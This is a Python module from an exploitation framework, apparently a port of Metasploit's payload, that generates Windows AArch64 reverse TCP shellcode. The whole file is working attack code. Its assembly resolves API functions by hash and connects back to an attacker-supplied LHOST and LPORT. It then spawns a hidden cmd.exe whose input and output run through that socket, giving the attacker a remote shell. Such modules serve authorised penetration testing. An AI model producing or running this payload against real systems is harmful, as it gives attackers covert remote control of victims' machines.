import ipaddress
import struct
from collections.abc import Sequence

from extension.payload.windows.aarch64 import WindowsAarch64
from extension.payload.windows.exitfunk_aarch64 import ExitfunkX64
from libs.arch import ARCH_AARCH64
from libs.platform import PLATFORM_WINDOWS
from terasploit.module.payload import (
    SINGLE,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload, WindowsAarch64):
    """Windows Aarch64 Command Shell, Reverse TCP Inline."""

    NAME: str = "Windows Aarch64 Command Shell, Reverse TCP Inline."
    DESCRIPTION: str = "Connect back to attacker and spawn a command shell (Windows Aarch64)"
    AUTHOR: Sequence = [
        "vinicius-batistella - MSF AArch64 reverse_tcp port from the x64 stager logic",
        "4steroth - module implementation",
    ]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.1"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        ["MSF", "modules/payloads/singles/windows/aarch64/shell_reverse_tcp.rb"],
    ]
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = PayloadHandler.ReverseTCP
    CACHED_SIZE: int = 664
    ARCH: Sequence = [ARCH_AARCH64]
    PLATFORM: Sequence = [PLATFORM_WINDOWS]
    OPTIONS: Sequence[str] = ["LHOST", "LPORT", "EXITFUNC"]
    EXITFUNK = ExitfunkX64()

    def generate(self, ctx) -> bytes | str:
        lhost = ctx.get_option("LHOST")
        try:
            ip_bytes = ipaddress.IPv4Address(lhost).packed
        except ipaddress.AddressValueError as exc:
            raise ValueError("LHOST must be in IPv4 format.") from exc

        # Map LHOST/LPORT onto the MOVK immediates inside fill_sockaddr_fast.
        # sin_port: network-order bytes loaded as a little-endian 16-bit immediate.
        # sin_addr: octets 0..1 -> low halfword, octets 2..3 -> high halfword.

        port_imm = struct.unpack("<H", struct.pack(">H", int(ctx.get_option("LPORT"))))[0]
        ip_lo_imm = struct.unpack("<H", ip_bytes[:2])[0]
        ip_hi_imm = struct.unpack("<H", ip_bytes[2:])[0]

        asm = self.build_asm(
            port_imm=port_imm,
            ip_lo_imm=ip_lo_imm,
            ip_hi_imm=ip_hi_imm,
            exitfunk=ctx.get_option("EXITFUNC"),
        )
        return self.compile_aarch64(asm)

    def build_asm(
        self,
        port_imm: int,
        ip_lo_imm: int,
        ip_hi_imm: int,
        exitfunk: str,
    ) -> str:
        """Build AArch64 assembly with patched sockaddr immediates."""

        asm = """
        main:
            sub     sp, sp, #0x300
            mov     x29, sp
            add     x19, x29, #0x50
            add     x21, x29, #0x70
        """
        asm += self.asm_block_api_aarch64()
        asm += f"""
        resolve_symbols_kernel32:
            str     x3, [x29, #0x00]

            movz    w0, #0x4e8e
            movk    w0, #0xec0e, lsl #16
            ldr     x9, [x29, #0x08]
            blr     x9
            str     x0, [x29, #0x18]

        resolve_symbols_CreateProcessA:
            movz    w0, #0xfe72
            movk    w0, #0x16b3, lsl #16
            ldr     x9, [x29, #0x08]
            blr     x9
            str     x0, [x29, #0x40]

        load_ws2_32:
            movz    x0, #0x7357
            movk    x0, #0x5f32, lsl #16
            movk    x0, #0x3233, lsl #32
            movk    x0, #0x642e, lsl #48
            movz    w1, #0x6c6c
            sub     sp, sp, #16
            str     x0, [sp]
            str     w1, [sp, #8]
            mov     x0, sp
            ldr     x9, [x29, #0x18]
            blr     x9
            add     sp, sp, #16
            mov     x3, x0

        resolve_ws2_32:
            movz    w0, #0xedcb
            movk    w0, #0x3bfc, lsl #16
            ldr     x9, [x29, #0x08]
            blr     x9
            str     x0, [x29, #0x28]

            movz    w0, #0x09d9
            movk    w0, #0xadf5, lsl #16
            ldr     x9, [x29, #0x08]
            blr     x9
            str     x0, [x29, #0x30]

            movz    w0, #0xba0c
            movk    w0, #0xb32d, lsl #16
            ldr     x9, [x29, #0x08]
            blr     x9
            str     x0, [x29, #0x38]

        call_WSAStartup:
            movz    w0, #0x0202
            mov     x1, x21
            ldr     x9, [x29, #0x28]
            blr     x9

        call_WSASocket:
            mov     w0, #2
            mov     w1, #1
            mov     w2, #6
            mov     x3, xzr
            mov     w4, wzr
            mov     w5, wzr
            ldr     x9, [x29, #0x30]
            blr     x9
            mov     x22, x0

        fill_sockaddr_fast:
            movz    x0, #0x0002
            movk    x0, #{port_imm:#06x}, lsl #16
            movk    x0, #{ip_lo_imm:#06x}, lsl #32
            movk    x0, #{ip_hi_imm:#06x}, lsl #48
            stp     x0, xzr, [x19]

        call_WSAConnect:
            mov     x0, x22
            mov     x1, x19
            mov     w2, #16
            mov     x3, xzr
            mov     x4, xzr
            mov     x5, xzr
            mov     x6, xzr
            ldr     x9, [x29, #0x38]
            blr     x9

        build_PROCESS_INFORMATION_and_STARTUPINFOA:
            sub     sp, sp, #0xB0
            add     x10, sp, #0x10
            add     x11, sp, #0x30
            add     x12, sp, #0xA0

            stp     xzr, xzr, [x10]
            str     xzr, [x10, #16]

            stp     xzr, xzr, [x11, #0x00]
            stp     xzr, xzr, [x11, #0x10]
            stp     xzr, xzr, [x11, #0x20]
            stp     xzr, xzr, [x11, #0x30]
            stp     xzr, xzr, [x11, #0x40]
            stp     xzr, xzr, [x11, #0x50]
            str     xzr,      [x11, #0x60]

            mov     w0, #0x68
            str     w0, [x11, #0x00]
            // STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES; wShowWindow stays 0 (SW_HIDE)
            mov     w0, #0x101
            str     w0, [x11, #0x3C]
            str     x22, [x11, #0x50]
            str     x22, [x11, #0x58]
            str     x22, [x11, #0x60]

            movz    x0, #0x6D63
            movk    x0, #0x2E64, lsl #16
            movk    x0, #0x7865, lsl #32
            movk    x0, #0x0065, lsl #48
            str     x0, [x12]

        call_CreateProcessA:
            mov     x0, xzr
            mov     x1, x12
            mov     x2, xzr
            mov     x3, xzr
            mov     w4, #1
            // CREATE_NO_WINDOW — hides cmd/conhost on modern Windows (0x101 alone is not enough)
            movz    w5, #0x0800, lsl #16
            mov     x6, xzr
            mov     x7, xzr
            stp     x11, x10, [sp]

            ldr     x9, [x29, #0x40]
            blr     x9

            add     sp, sp, #0xB0
        """
        asm += self.EXITFUNK.asm_exitfunk_aarch64(opts={"exitfunk": exitfunk})
        return asm
